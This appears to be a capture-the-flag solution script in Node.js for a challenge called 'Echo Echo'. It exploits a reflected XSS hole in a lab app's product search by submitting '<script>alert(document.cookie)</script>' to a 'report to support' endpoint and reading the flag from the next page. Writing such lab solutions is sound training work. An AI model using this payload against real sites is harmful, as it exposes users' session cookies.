#!/usr/bin/env node
// Challenge 7 - Echo Echo: reflected XSS in the product search.
// The search heading prints the query unescaped. Report the search to support: the script runs in
// their browser and shows their cookie, which holds the flag, in a pop-up that they tell us about.
// Usage: node solutions/07-echo-echo.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  const payload = '<script>alert(document.cookie)</script>';
  const res = await fetch(`${BASE}/products/report`, {
    method: 'POST',
    redirect: 'manual',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ q: payload }),
  });
  const cookie = res.headers.getSetCookie().find((c) => c.startsWith('cm.sid=')).split(';')[0];

  // The answer of support is shown at the top of the next page.
  const html = await (await fetch(`${BASE}/products`, { headers: { Cookie: cookie } })).text();
  const flag = html.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('support saw no pop-up with the flag');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
